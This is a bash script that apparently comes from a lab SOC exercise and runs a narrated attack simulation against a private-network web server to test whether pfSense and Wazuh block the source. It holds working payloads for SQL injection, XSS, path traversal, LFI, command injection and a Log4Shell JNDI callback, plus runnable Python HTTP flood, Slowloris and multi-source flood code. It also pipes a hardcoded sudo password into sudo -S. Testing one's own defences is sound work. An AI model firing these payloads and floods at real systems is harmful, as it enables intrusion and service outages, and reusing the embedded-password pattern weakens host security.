#!/bin/bash
# =============================================================================
#  attack_sim.sh (v2) - narrated SOC attack simulation.
#  For each attack it shows WHAT is happening, the exact request, the response,
#  and explicitly WHAT pfSense is doing (PASSING vs BLOCKING - drop vs refused),
#  then prints a plain-English analysis at the end.
#
#  Usage: ./attack_sim.sh [--target URL] [--src IP] [--auto] [--delay S] [--no-color]
# =============================================================================
set -u
TARGET="http://192.168.10.109"; SRCIP=""; AUTO=0; DELAY=1; NOCOL=0
while [ $# -gt 0 ]; do case "$1" in
  -t|--target) TARGET="${2:?}"; shift 2;;
  --src) SRCIP="${2:?}"; shift 2;;
  --auto) AUTO=1; shift;;
  --delay) DELAY="${2:-1}"; shift 2;;
  --no-color) NOCOL=1; shift;;
  -h|--help) sed -n '2,9p' "$0"; exit 0;;
  *) echo "unknown arg: $1"; exit 2;;
esac; done
HP="${TARGET#*://}"; HP="${HP%%/*}"; HOST="${HP%%:*}"
case "$HP" in *:*) PORT="${HP##*:}";; *) PORT=80;; esac

# ensure the chosen source IP exists (self-heal: add it as a secondary addr if missing)
if [ -n "$SRCIP" ] && ! ip -o -4 addr show 2>/dev/null | grep -qw "$SRCIP"; then
  _dev=$(ip -o -4 route show default 2>/dev/null | awk '{print $5;exit}')
  [ -n "$_dev" ] && echo wizard | sudo -S -p "" ip addr add "$SRCIP/24" dev "$_dev" 2>/dev/null
fi

STAMP=$(date +%Y%m%d_%H%M%S); BASE="$HOME/soc_attack_sim_$STAMP"; mkdir -p "$BASE"; cd "$BASE" || exit 1
LOG="$BASE/attack_run.log"; TSV="$BASE/results.tsv"
printf 'num\tattack\tresult\thttp\tcategory\tdetail\n' > "$TSV"; : > "$LOG"

TOTAL=0; PASS=0; BLOCKED=0; REFUSED=0; ERROR=0; SKIP=0; FIRSTBLOCK=0; IDX=0
CUR_TITLE=""; CUR_CAT=""; STATUS=""; HTTP=""; DETAILV=""
TN=19

if [ "$NOCOL" -eq 0 ] && [ -t 1 ]; then
  RED=$'\033[31m'; GRN=$'\033[32m'; YEL=$'\033[33m'; CYA=$'\033[36m'; BLD=$'\033[1m'; DIM=$'\033[2m'; RST=$'\033[0m'
else RED=; GRN=; YEL=; CYA=; BLD=; DIM=; RST=; fi
say(){ printf '%s\n' "$*" | tee -a "$LOG" >&2; }

# what is pfSense doing at L4 for our source right now? -> OPEN / REFUSED / TIMEOUT
tcp_state(){ python3 - "$1" "$2" "${3:-}" <<'PY' 2>/dev/null
import socket,sys
h=sys.argv[1]; p=int(sys.argv[2]); src=sys.argv[3] if len(sys.argv)>3 else ""
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM); s.settimeout(4)
try:
    if src: s.bind((src,0))
    s.connect((h,p)); print("OPEN")
except socket.timeout: print("TIMEOUT")
except ConnectionRefusedError: print("REFUSED")
except OSError: print("ERR")
PY
}
begin(){
  IDX=$((IDX+1)); CUR_TITLE="$1"; CUR_CAT="$2"
  say ""
  printf '%s%s[%d/%d]%s %s%s%s   [%s]\n' "$BLD" "$CYA" "$IDX" "$TN" "$RST" "$BLD" "$CUR_TITLE" "$RST" "$CUR_CAT" | tee -a "$LOG" >&2
  printf '   %sWhat:%s %s\n' "$BLD" "$RST" "$3" | tee -a "$LOG" >&2
  printf '   %sDo  :%s %s\n' "$BLD" "$RST" "$4" | tee -a "$LOG" >&2
}
# probe <method> <path> [curl-extras...] : runs it and prints response + pfSense verdict
probe(){
  local m="$1" path="$2"; shift 2
  local url="${TARGET%/}$path" out="$BASE/.o_${IDX}.out"
  local IF=(); [ -n "$SRCIP" ] && IF=(--interface "$SRCIP")
  local t0 t1 dur code rc sz hc
  t0=$(date +%s.%N 2>/dev/null || date +%s)
  code=$(curl -s -m6 "${IF[@]}" -o "$out" -w '%{http_code} %{size_download}' -X "$m" "$@" "$url" 2>>"$LOG"); rc=$?
  t1=$(date +%s.%N 2>/dev/null || date +%s)
  dur=$(awk -v a="$t0" -v b="$t1" 'BEGIN{printf "%.2f",(b-a)}')
  sz="${code#* }"; hc="${code%% *}"
  if [ "$rc" -eq 0 ] && [ -n "$hc" ] && [ "$hc" != "000" ]; then
    STATUS=PASS; HTTP="$hc"; DETAILV="HTTP $hc in ${dur}s (${sz}B)"
    printf '   %sResult:%s target replied %sHTTP %s%s in %ss (%s bytes)\n' "$BLD" "$RST" "$GRN" "$hc" "$RST" "$dur" "$sz" | tee -a "$LOG" >&2
    printf '   %spfSense:%s %sPASSING - request REACHED the target (your source is NOT blocked)%s\n' "$BLD" "$RST" "$GRN" "$RST" | tee -a "$LOG" >&2
  elif [ "$rc" -eq 28 ]; then
    STATUS=BLOCKED; HTTP="-"; DETAILV="DROPPED/timeout (${dur}s)"
    printf '   %sResult:%s %sNO REPLY - connection TIMED OUT after %ss (SYN silently dropped, no RST)%s\n' "$BLD" "$RST" "$RED" "$dur" "$RST" | tee -a "$LOG" >&2
    printf '   %spfSense:%s %sBLOCKING - the firewall DROPPED your source IP (most likely it is in WZ_BLOCK)%s\n' "$BLD" "$RST" "$RED" "$RST" | tee -a "$LOG" >&2
  elif [ "$rc" -eq 7 ]; then
    STATUS=REFUSED; HTTP="-"; DETAILV="REFUSED (RST)"
    printf '   %sResult:%s %sconnection REFUSED (got a RST) after %ss%s\n' "$BLD" "$RST" "$YEL" "$dur" "$RST" | tee -a "$LOG" >&2
    printf '   %spfSense:%s %sREACHED but refused - host is up, port closed (NOT a silent firewall drop)%s\n' "$BLD" "$RST" "$YEL" "$RST" | tee -a "$LOG" >&2
  else
    STATUS=ERROR; HTTP="-"; DETAILV="curl rc=$rc"
    printf '   %sResult:%s %scurl error rc=%s after %ss%s\n' "$BLD" "$RST" "$YEL" "$rc" "$dur" "$RST" | tee -a "$LOG" >&2
    printf '   %spfSense:%s inconclusive (client-side error)%s\n' "$BLD" "$RST" "$RST" | tee -a "$LOG" >&2
  fi
}
record(){
  TOTAL=$((TOTAL+1))
  case "$STATUS" in
    PASS) PASS=$((PASS+1));;
    BLOCKED) BLOCKED=$((BLOCKED+1)); [ "$FIRSTBLOCK" -eq 0 ] && FIRSTBLOCK=$IDX;;
    REFUSED) REFUSED=$((REFUSED+1));;
    SKIP) SKIP=$((SKIP+1));;
    *) ERROR=$((ERROR+1));;
  esac
  printf '%s\t%s\t%s\t%s\t%s\t%s\n' "$IDX" "$CUR_TITLE" "$STATUS" "$HTTP" "$CUR_CAT" "$DETAILV" >> "$TSV"
  local st; [ "$STATUS" = BLOCKED ] && st="${RED}BLOCKING${RST}" || st="${GRN}PASSING${RST}"
  printf '   %s-> pfSense now: %s %s   |   totals: PASS=%d BLOCKED=%d REFUSED=%d%s\n' "$DIM" "$st" "$RST" "$PASS" "$BLOCKED" "$REFUSED" "$RST" | tee -a "$LOG" >&2
}
nxt(){ [ "$AUTO" -eq 1 ] && { sleep "$DELAY"; return 0; }
  printf '\n%s   >> press ENTER for the next attack, or  q  ENTER to stop <<%s ' "$BLD" "$RST" >&2
  local a; if [ -r /dev/tty ]; then read -r a </dev/tty; else read -r a || true; fi; case "${a:-}" in q|Q) return 1;; esac; }
a1(){ begin "Baseline GET (control)" control "Fetch the home page normally - confirms the target is reachable at all" "curl GET ${TARGET}/"; probe GET "/"; record; }
a2(){ begin "SQL Injection (UNION)" sqli "Push SQL into a parameter to try to dump DB columns" "curl GET /?id=1 UNION SELECT 1,2,3"; probe GET "/?id=1%20UNION%20SELECT%201,2,3"; record; }
a3(){ begin "SQL Injection (boolean)" sqli "Boolean-based SQLi payload" "curl GET /?id=1' AND '1'='1"; probe GET "/?id=1%27%20AND%20%271%27%3D%271"; record; }
a4(){ begin "SQL Injection (time-based)" sqli "Time-based blind SQLi (SLEEP) to prove injection" "curl GET /?id=1' AND SLEEP(3)--"; probe GET "/?id=1%27%20AND%20SLEEP(3)--"; record; }
a5(){ begin "Reflected XSS" xss "Inject a <script> tag to test output encoding" "curl GET /?q=<script>alert(1)</script>"; probe GET "/?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E"; record; }
a6(){ begin "Path traversal" traversal "Try to read /etc/passwd using ../ sequences" "curl GET /../../../../etc/passwd"; probe GET "/../../../../etc/passwd" --path-as-is; record; }
a7(){ begin "Local File Inclusion" lfi "php://filter wrapper to read a source file" "curl GET /?file=php://filter/.../resource=index.php"; probe GET "/?file=php%3A%2F%2Ffilter%2Fconvert.base64-encode%2Fresource%3Dindex.php"; record; }
a8(){ begin "OS command injection" cmdi "Inject shell metacharacters to run commands" "curl GET /?cmd=;id;uname -a"; probe GET "/?cmd=%3Bid%3Buname%20-a"; record; }
a9(){ begin "Known scanner User-Agent (sqlmap)" recon "Announce as sqlmap - many IDS/WAF block known scanner UAs" "curl GET / -A sqlmap/1.7.2"; probe GET "/" -A "sqlmap/1.7.2#stable (http://sqlmap.org)"; record; }
a10(){ begin "Log4Shell JNDI probe" rce 'Send the Log4j JNDI payload in a header' 'curl GET / -H "X-Api-Version: ${jndi:ldap://attacker:1389/a}"'; probe GET "/" -H 'X-Api-Version: ${jndi:ldap://192.168.10.244:1389/a}'; record; }
a11(){ begin "Oversized payload (3 KB)" dos "Send a very long parameter (buffer/WAF size limits)" "curl GET /?q=<3000 x 'A'>"; local x; x=$(head -c 3000 /dev/zero | tr '\0' A); probe GET "/?q=$x"; record; }
a12(){ begin "Nikto UA + spoofed XFF" recon "Spoof a scanner UA and X-Forwarded-For to look internal" "curl GET / -A Nikto/2.5.0 -H X-Forwarded-For: 127.0.0.1"; probe GET "/" -A "Nikto/2.5.0" -H 'X-Forwarded-For: 127.0.0.1'; record; }
a13(){ begin "Rapid-fire burst (12 requests)" brute "12 quick requests in a row (looks like brute force / DoS)" "curl x12 GET /?p=N"
  local i ok=0 code rc; local IF=(); [ -n "$SRCIP" ] && IF=(--interface "$SRCIP")
  for i in $(seq 12); do code=$(curl -s -m3 "${IF[@]}" -o /dev/null -w '%{http_code}' "${TARGET}/?p=$i" 2>>"$LOG"); rc=$?; [ "$rc" -eq 0 ] && [ "$code" != 000 ] && ok=$((ok+1)); done
  if [ "$ok" -gt 0 ]; then STATUS=PASS; DETAILV="$ok/12 answered"; printf '   %sResult:%s %s%d/12 requests answered%s\n' "$BLD" "$RST" "$GRN" "$ok" "$RST" | tee -a "$LOG" >&2; printf '   %spfSense:%s %sPASSING - the burst reached the target%s\n' "$BLD" "$RST" "$GRN" "$RST" | tee -a "$LOG" >&2
  else STATUS=BLOCKED; DETAILV="0/12 answered (dropped)"; printf '   %sResult:%s %s0/12 answered - everything dropped%s\n' "$BLD" "$RST" "$RED" "$RST" | tee -a "$LOG" >&2; printf '   %spfSense:%s %sBLOCKING - firewall dropped the whole burst%s\n' "$BLD" "$RST" "$RED" "$RST" | tee -a "$LOG" >&2; fi
  record; }
a14(){ begin "Host header injection" recon "Send a bogus Host header (cache poisoning / routing abuse)" "curl GET / -H Host: evil.example"; probe GET "/" -H 'Host: evil.example'; record; }
a15(){ begin "PUT upload attempt" upload "Try an HTTP PUT to upload a file" "curl PUT /upload -H Content-Type: text/xml --data XML"; probe PUT "/upload" -H 'Content-Type: application/xml' --data '<?xml version="1.0"?><x>1</x>'; record; }
a16(){ begin "Port scan (TCP probe)" recon "Probe common TCP ports to see what pfSense reveals at L4" "connect $HOST ports 22,80,443,3389 (src ${SRCIP:-primary})"
  local res; res=$(python3 - "$HOST" "${SRCIP:-}" <<'PY'
import socket,sys
h=sys.argv[1]; src=sys.argv[2] if len(sys.argv)>2 else ""
op=cl=fi=0
for p in (22,80,443,3389):
    s=socket.socket(); s.settimeout(3)
    try:
        if src: s.bind((src,0))
        s.connect((h,p)); print("  port %d: OPEN"%p); op+=1
    except ConnectionRefusedError: print("  port %d: closed (RST)"%p); cl+=1
    except socket.timeout: print("  port %d: filtered (dropped)"%p); fi+=1
    except OSError as e: print("  port %d: err %s"%(p,e))
    finally: s.close()
print("SUMMARY open=%d closed=%d filtered=%d"%(op,cl,fi))
PY
)
  printf '%s\n' "$res" | tee -a "$LOG" >&2
  local op fi; op=$(printf '%s\n' "$res" | sed -n 's/.*open=\([0-9]*\).*/\1/p'); fi=$(printf '%s\n' "$res" | sed -n 's/.*filtered=\([0-9]*\).*/\1/p')
  if [ "${op:-0}" -gt 0 ]; then STATUS=PASS; DETAILV="port(s) OPEN"; printf '   %spfSense:%s %sPASSING - at least one port OPEN (pfSense allowed it)%s\n' "$BLD" "$RST" "$GRN" "$RST" | tee -a "$LOG" >&2
  elif [ "${fi:-0}" -gt 0 ]; then STATUS=BLOCKED; DETAILV="all ports filtered (dropped)"; printf '   %spfSense:%s %sBLOCKING - ports FILTERED (pfSense dropped every probe)%s\n' "$BLD" "$RST" "$RED" "$RST" | tee -a "$LOG" >&2
  else STATUS=REFUSED; DETAILV="host up, ports closed"; printf '   %spfSense:%s %sREACHED - host answered with RST (ports closed)%s\n' "$BLD" "$RST" "$YEL" "$RST" | tee -a "$LOG" >&2; fi
  record; }
# ---- DDoS cases ----
a17(){ begin "DDoS: HTTP GET flood (L7 volumetric)" dos "Hammer the web target with many fast GETs for a few seconds" "python flood: 30 workers x 10s to ${TARGET}"
  local out="$BASE/flood.out"
  python3 - "$HOST" "$PORT" "${SRCIP:-}" 30 10 <<'PY' > "$out" 2>>"$LOG"
import socket,sys,time,threading
h=sys.argv[1]; p=int(sys.argv[2]); src=sys.argv[3]; W=int(sys.argv[4]); D=int(sys.argv[5])
ok=0; err=0; lk=threading.Lock(); end=time.time()+D
def worker():
    global ok,err
    while time.time()<end:
        s=socket.socket(); s.settimeout(2)
        try:
            if src: s.bind((src,0))
            s.connect((h,p)); s.sendall(b"GET /?flood=1 HTTP/1.0\r\nHost: t\r\n\r\n"); s.recv(64)
            with lk: ok+=1
        except Exception:
            with lk: err+=1
        finally: s.close()
ts=[threading.Thread(target=worker) for _ in range(W)]
for t in ts: t.start()
for t in ts: t.join()
print("ok=%d err=%d"%(ok,err))
PY
  local ok err; ok=$(sed -n 's/.*ok=\([0-9]*\).*/\1/p' "$out"|head -1); err=$(sed -n 's/.*err=\([0-9]*\).*/\1/p' "$out"|head -1)
  printf '   %sResult:%s flood -> answered=%s dropped=%s\n' "$BLD" "$RST" "${ok:-0}" "${err:-0}" | tee -a "$LOG" >&2
  if [ "${ok:-0}" -gt 0 ]; then STATUS=PASS; DETAILV="flood served ${ok:-0} (dropped ${err:-0})"; printf '   %spfSense:%s %sPASSING - target absorbed/answered the flood%s\n' "$BLD" "$RST" "$GRN" "$RST" | tee -a "$LOG" >&2
  else STATUS=BLOCKED; DETAILV="flood dropped (0 answered)"; printf '   %spfSense:%s %sBLOCKING - flood blocked (0 answered)%s\n' "$BLD" "$RST" "$RED" "$RST" | tee -a "$LOG" >&2; fi
  record; }

a18(){ begin "DDoS: Slowloris (slow HTTP)" dos "Open many slow half-open HTTP connections and hold them (resource exhaustion)" "python slowloris: 120 sockets held 12s to ${HOST}:${PORT}"
  local out="$BASE/slow.out"
  python3 - "$HOST" "$PORT" "${SRCIP:-}" 120 12 <<'PY' > "$out" 2>>"$LOG"
import socket,sys,time
h=sys.argv[1]; p=int(sys.argv[2]); src=sys.argv[3]; N=int(sys.argv[4]); D=int(sys.argv[5])
held=0; socks=[]
for _ in range(N):
    s=socket.socket(); s.settimeout(3)
    try:
        if src: s.bind((src,0))
        s.connect((h,p)); s.sendall(b"GET / HTTP/1.1\r\nHost: t\r\n"); held+=1; socks.append(s)
    except Exception:
        try: s.close()
        except Exception: pass
time.sleep(D)
alive=0
for s in socks:
    try: s.sendall(b"X-a: b\r\n"); alive+=1
    except Exception: pass
for s in socks:
    try: s.close()
    except Exception: pass
print("held=%d alive=%d"%(held,alive))
PY
  local held alive; held=$(sed -n 's/.*held=\([0-9]*\).*/\1/p' "$out"|head -1); alive=$(sed -n 's/.*alive=\([0-9]*\).*/\1/p' "$out"|head -1)
  printf '   %sResult:%s slowloris -> opened=%s still-open=%s\n' "$BLD" "$RST" "${held:-0}" "${alive:-0}" | tee -a "$LOG" >&2
  if [ "${held:-0}" -gt 0 ]; then STATUS=PASS; DETAILV="opened ${held:-0} slow sockets"; printf '   %spfSense:%s %sPASSING - %s slow connections accepted%s\n' "$BLD" "$RST" "$GRN" "${held:-0}" "$RST" | tee -a "$LOG" >&2
  else STATUS=BLOCKED; DETAILV="0 slow sockets opened"; printf '   %spfSense:%s %sBLOCKING - no slow connections accepted%s\n' "$BLD" "$RST" "$RED" "$RST" | tee -a "$LOG" >&2; fi
  record; }

a19(){ begin "DDoS: multi-source flood (botnet-style)" dos "Flood concurrently from several source IPs (distributed look)" "add src IPs .241-.243, flood ${TARGET} from each"
  local dev pref; dev=$(ip -o -4 route show default 2>/dev/null | awk '{print $5;exit}'); pref="${SRCIP%.*}"
  if [ -n "$pref" ] && [ -n "$dev" ]; then
    for i in 241 242 243; do echo wizard | sudo -S -p "" ip addr add "$pref.$i/24" dev "$dev" 2>/dev/null; done
  fi
  local out="$BASE/multi.out"
  python3 - "$HOST" "$PORT" "$pref" <<'PY' > "$out" 2>>"$LOG"
import socket,sys,time,threading
h=sys.argv[1]; p=int(sys.argv[2]); pref=sys.argv[3]
srcs=[("%s.%d"%(pref,i)) for i in (241,242,243)] if pref else ['']
ok=0; err=0; lk=threading.Lock(); end=time.time()+8
def worker(src):
    global ok,err
    while time.time()<end:
        s=socket.socket(); s.settimeout(2)
        try:
            if src: s.bind((src,0))
            s.connect((h,p)); s.sendall(b"GET /?m=1 HTTP/1.0\r\nHost: t\r\n\r\n"); s.recv(48)
            with lk: ok+=1
        except Exception:
            with lk: err+=1
        finally: s.close()
ts=[threading.Thread(target=worker,args=(x,)) for x in srcs for _ in range(10)]
for t in ts: t.start()
for t in ts: t.join()
print("ok=%d err=%d srcs=%s"%(ok,err,','.join(srcs)))
PY
  local ok err; ok=$(sed -n 's/.*ok=\([0-9]*\).*/\1/p' "$out"|head -1); err=$(sed -n 's/.*err=\([0-9]*\).*/\1/p' "$out"|head -1)
  printf '   %sResult:%s multi-source -> answered=%s dropped=%s\n' "$BLD" "$RST" "${ok:-0}" "${err:-0}" | tee -a "$LOG" >&2
  if [ "${ok:-0}" -gt 0 ]; then STATUS=PASS; DETAILV="multi-source served ${ok:-0}"; printf '   %spfSense:%s %sPASSING - absorbed multi-source flood%s\n' "$BLD" "$RST" "$GRN" "$RST" | tee -a "$LOG" >&2
  else STATUS=BLOCKED; DETAILV="multi-source dropped (0 answered)"; printf '   %spfSense:%s %sBLOCKING - multi-source flood dropped%s\n' "$BLD" "$RST" "$RED" "$RST" | tee -a "$LOG" >&2; fi
  record; }

ATT="a1 a2 a3 a4 a5 a6 a7 a8 a9 a10 a11 a12 a13 a14 a15 a16 a17 a18 a19"

say "================================================================================"
say " NARRATED SOC ATTACK SIMULATION"
say "   attacker : $(hostname)   src=${SRCIP:-<primary>}   target=$TARGET"
say "   results  : $BASE   mode=$([ "$AUTO" -eq 1 ] && echo AUTO || echo interactive)"
say "================================================================================"
say " WHAT THE LINES MEAN:"
say "   Result  : target replied (HTTP code)     OR no reply (timeout / refused)"
say "   pfSense : PASSING  = request REACHED the target (your source is not blocked)"
say "             BLOCKING = firewall DROPPED your source (SYN timed out) - auto-blocked"
say "             REACHED  = pfSense passed it but the target REFUSED the port (RST)"
say ""
INIT=$(tcp_state "$HOST" "$PORT" "$SRCIP")
case "$INIT" in
  OPEN)    say " Preflight: ${GRN}pfSense is PASSING${RST} - $HOST:$PORT is OPEN, attacks will reach the target";;
  TIMEOUT) say " Preflight: ${RED}pfSense is BLOCKING${RST} - $HOST:$PORT times out (source is likely already in WZ_BLOCK)";;
  REFUSED) say " Preflight: pfSense REACHED but $HOST:$PORT is REFUSED (target port closed)";;
  *)       say " Preflight: state undetermined ($INIT)";;
esac

IDX=0
for fn in $ATT; do
  $fn
  [ "$IDX" -lt "$TN" ] && { nxt || { say ""; say " Stopped by user after $IDX attack(s)."; break; }; }
done

FINAL=$(tcp_state "$HOST" "$PORT" "$SRCIP")
say ""; say "================================ ANALYSIS ================================"
printf ' attacks run                : %d\n' "$TOTAL" | tee -a "$LOG" >&2
printf ' %sALLOWED  (reached target)  : %d%s\n' "$GRN" "$PASS" "$RST" | tee -a "$LOG" >&2
printf ' %sBLOCKED  (pfSense dropped) : %d%s\n' "$RED" "$BLOCKED" "$RST" | tee -a "$LOG" >&2
printf ' %sREFUSED  (target sent RST) : %d%s\n' "$YEL" "$REFUSED" "$RST" | tee -a "$LOG" >&2
printf ' ERROR / SKIP               : %d / %d\n' "$ERROR" "$SKIP" | tee -a "$LOG" >&2
say "-------------------------------------------------------------------------"
if [ "$BLOCKED" -gt 0 ] && [ "$PASS" -gt 0 ]; then
  say " INTERPRETATION: pfSense STARTED BLOCKING your source mid-run (first BLOCKED"
  say " at attack #$FIRSTBLOCK). That is the SOC working end-to-end: Wazuh detected"
  say " the attack and the active-response added ${SRCIP:-your IP} to WZ_BLOCK."
elif [ "$BLOCKED" -gt 0 ] && [ "$PASS" -eq 0 ]; then
  say " INTERPRETATION: EVERY attack was BLOCKED - pfSense is dropping your source"
  say " for the whole run (already auto-blocked, or a firewall rule blocks it)."
else
  say " INTERPRETATION: pfSense did NOT block during this run (0 BLOCKED). Requests"
  say " were allowed. If you expected a block, verify the detections hit a rule in the"
  say " AR <rules_id> (add the rule id to active-response/ossec-active-response.conf)."
fi
say " pfSense state at end: $FINAL"
say "========================================================================="

REPORT="$BASE/report.md"
{ echo "# SOC Attack Simulation Report (narrated)"; echo
  echo "- Date: $(date -u +%FT%TZ)"; echo "- Attacker: $(hostname) src ${SRCIP:-<primary>}"; echo "- Target: $TARGET"; echo
  echo "| # | Attack | Result | HTTP | Category | Detail |"; echo "|---|---|---|---|---|---|"
  awk -F'\t' 'NR>1{printf "| %s | %s | %s | %s | %s | %s |\n",$1,$2,$3,$4,$5,$6}' "$TSV"
  echo; echo "**Attacks: $TOTAL - ALLOWED $PASS, BLOCKED $BLOCKED, REFUSED $REFUSED, ERROR $ERROR, SKIP $SKIP**"
  [ "$BLOCKED" -gt 0 ] && { echo; echo "pfSense began blocking at attack #$FIRSTBLOCK (source entered WZ_BLOCK)."; }
} > "$REPORT"
say ""; say " report -> $REPORT"; say " log    -> $LOG"